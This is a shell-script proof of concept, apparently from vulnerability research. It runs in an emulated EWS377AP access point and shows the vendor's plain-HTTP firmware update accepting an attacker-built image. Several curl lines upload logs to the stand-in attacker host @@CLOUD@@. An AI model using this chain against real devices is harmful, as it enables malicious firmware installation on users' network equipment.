#!/bin/sh
# B07-16 PoC - runs inside the emulated EWS377AP v3 (vendor userland, ARM, QEMU virt).
#
# @@CLOUD@@ is the firmware server address ("fw_url") that the vendor code passes to its scripts.
# An on-path attacker answers these plain-HTTP requests instead of the vendor server.
# The vendor scripts are executed unmodified; /sbin/sysupgrade is only run in --test mode
# (image validation only, nothing is flashed - the VM has no NAND anyway).
export PATH=/sbin:/usr/sbin:/bin:/usr/bin
CLOUD="@@CLOUD@@"

# wait for the end of the vendor rc sequence (S99zz_lab_end touches /lab/rc-complete)
exec >>/dev/console 2>&1
i=0
while [ ! -f /lab/rc-complete ] && [ "$i" -lt 66 ]; do sleep 5; i=$((i+1)); done
if [ -f /lab/rc-complete ]; then r=yes; else r="NO (timed out)"; fi
w=$i
# From here on the transcript goes to /tmp/poc.log (tmpfs). It is pushed to the fake server every
# 20 s (so the host can follow it) and uploaded once at the end.
exec >/tmp/poc.log 2>&1
echo "=== B07-16 POC START ==="
echo "[lab] virtio-serial ports: $(ls /dev/vport* 2>&1 | tr '\n' ' ')"
echo "[lab] vendor rc sequence finished: $r (waited $((w*5)) s), uptime: $(cut -d' ' -f1 /proc/uptime) s"
if ! ifconfig | grep -q '10.0.2.15'; then
    nic=eth0
    [ -d /sys/class/net/br-lan/brif/eth0 ] && nic=br-lan
    ifconfig "$nic" up
    ifconfig "$nic:7" 10.0.2.15 netmask 255.255.255.0 up
fi
echo "[lab] device: $(head -2 /etc/version 2>/dev/null | tr '\n' ' ')model=$(cat /tmp/sysinfo/model 2>/dev/null)"
echo "[lab] firmware server used by the vendor scripts (fw_url): http://$CLOUD  [attacker-controlled]"
echo "[lab] /proc/mtd: $(ls /proc/mtd 2>&1) (no NAND in the VM: flashing is out of scope, validation only)"
# progress channel: push the transcript to the fake server every 20 s (best effort, output discarded)
( while :; do sleep 20; curl -s -m 8 -T /tmp/poc.log "http://$CLOUD/progress/poc.log" -o /dev/null 2>/dev/null; done ) &
echo "[lab] web UI on the device itself: HTTP $(curl -s -o /dev/null -w '%{http_code}' -m 5 http://127.0.0.1:/ 2>&1) for GET http://127.0.0.1/"

show_list() {
    echo "--- /tmp/new_fw_info_ori (HTTP response body saved by the vendor script):"
    cat /tmp/new_fw_info_ori 2>&1
    echo
    echo "--- /tmp/new_fw_info (re-encoded by jshn):"
    cat /tmp/new_fw_info 2>&1
    echo
    echo "--- /tmp/newfwmd5sum: $(cat /tmp/newfwmd5sum 2>&1)"
}

md5_gate() {
    a=$(cat /tmp/newfwmd5sum 2>/dev/null | tr -d '\n')
    b=$(md5sum /tmp/firmware.img 2>/dev/null | awk '{print $1}' | tr -d '\n')
    echo "[vendor md5 gate] expected, from HTTP lastfwlist : $a"
    echo "[vendor md5 gate] md5sum /tmp/firmware.img         : $b"
    if [ -n "$b" ] && [ "$a" = "$b" ]; then
        echo "[vendor md5 gate] RESULT: MATCH -> vendor code goes on to /sbin/sysupgrade"
    else
        echo "[vendor md5 gate] RESULT: MISMATCH -> API_FILE_MD5SUM_ERROR"
    fi
}

sysupgrade_test() {
    rm -f /tmp/sysupgrade.trace /tmp/ubi-*.bin /tmp/wififw_*.bin /tmp/script.bin
    sh -x /sbin/sysupgrade --test /tmp/firmware.img >/tmp/sysupgrade.trace 2>&1
    rc=$?
    echo "--- \$ sh -x /sbin/sysupgrade --test /tmp/firmware.img      [$1]"
    grep -n -E 'header -x|MD5 check|Checksum|header: Return|decoding image|magic num|dumpimage|Image check|valid FIT|Error:|Warning:|Rebooting|Version check|versions' /tmp/sysupgrade.trace | cut -c1-220
    echo "[sysupgrade --test exit status: $rc]   (0 = vendor image checks passed, 1 = rejected)"
    ls -l /tmp/firmware.img /tmp/ubi-*.bin /tmp/wififw_*.bin /tmp/script.bin 2>&1
    md5sum /tmp/ubi-*.bin 2>/dev/null
}

echo "=== STEP 1: firmware list, plain HTTP, vendor script unmodified ==="
echo "\$ sh /sbin/getLatestFWInfo.sh $CLOUD"
sh /sbin/getLatestFWInfo.sh "$CLOUD"
echo "[getLatestFWInfo.sh exit status: $?]"
show_list

echo "=== STEP 2: firmware download, plain HTTP, vendor script unmodified ==="
echo "\$ sh /sbin/doDownloadFW.sh 7331 $CLOUD"
sh /sbin/doDownloadFW.sh 7331 "$CLOUD"
echo "[doDownloadFW.sh exit status: $?]"
ls -l /tmp/firmware.img
echo "Senao header (first 0x60 bytes) of the downloaded image:"
hexdump -C -n 96 /tmp/firmware.img

echo "=== STEP 3: vendor MD5 gate (same commands as lib/libsnjson.so) ==="
md5_gate

echo "=== STEP 4: vendor image validation on the attacker-built image ==="
sysupgrade_test "attacker-built image"

echo "=== CONTROL A: damaged copy of the attacker-built image (1 flipped byte, stale MD5) ==="
rm -f /tmp/firmware.img /www/firmware.img
sh /sbin/doDownloadFW.sh 7332 "$CLOUD"
echo "[doDownloadFW.sh exit status: $?]"
md5_gate
sysupgrade_test "damaged copy"

echo "=== CONTROL B: genuine vendor image v3.9.3.2, downloaded the same way ==="
rm -f /tmp/firmware.img /www/firmware.img
sh /sbin/doDownloadFW.sh 7330 "$CLOUD"
echo "[doDownloadFW.sh exit status: $?]"
echo "md5sum of the genuine container: $(md5sum /tmp/firmware.img | awk '{print $1}')"
sysupgrade_test "genuine vendor image"

echo "[lab] listening sockets at the end:"; netstat -lnt 2>/dev/null | grep -E ':(80|443|4430|9090) '
echo "=== B07-16 POC DONE ==="
curl -s -m 20 -T /tmp/poc.log "http://$CLOUD/upload/poc.log" -o /dev/null 2>/dev/null
sleep 25
